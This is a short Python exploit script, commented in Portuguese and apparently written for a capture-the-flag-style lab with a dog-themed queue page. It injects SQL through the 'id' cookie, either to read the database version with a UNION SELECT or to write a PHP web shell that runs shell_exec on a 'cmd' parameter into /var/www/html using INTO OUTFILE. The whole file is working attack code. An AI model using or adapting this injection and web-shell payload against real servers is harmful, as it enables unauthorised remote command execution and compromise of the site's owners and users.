#!/usr/bin/env python3
"""Testa a injeção no cookie da fila e cria uma shell PHP no laboratório."""
import argparse
import re
import urllib.request


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("url", help="URL base, por exemplo http://<IP>")
    parser.add_argument("cookie", help="Valor atual do cookie id")
    parser.add_argument("action", choices=("version", "shell"))
    args = parser.parse_args()

    if args.action == "version":
        suffix = "' UNION SELECT 1, @@version-- -"
    else:
        php = b'<?php echo shell_exec($_GET["cmd"]); ?>'
        suffix = (
            "' INTO OUTFILE '/var/www/html/dog-shell.php' "
            "LINES TERMINATED BY 0x" + php.hex() + "-- -"
        )
    request = urllib.request.Request(
        args.url.rstrip("/") + "/", headers={"Cookie": "id=" + args.cookie + suffix}
    )
    with urllib.request.urlopen(request, timeout=10) as response:
        page = response.read().decode("utf-8", "replace")
    match = re.search(r"You are number ([^<]+) in the queue", page)
    print(match.group(1) if match else page[:300])


if __name__ == "__main__":
    main()
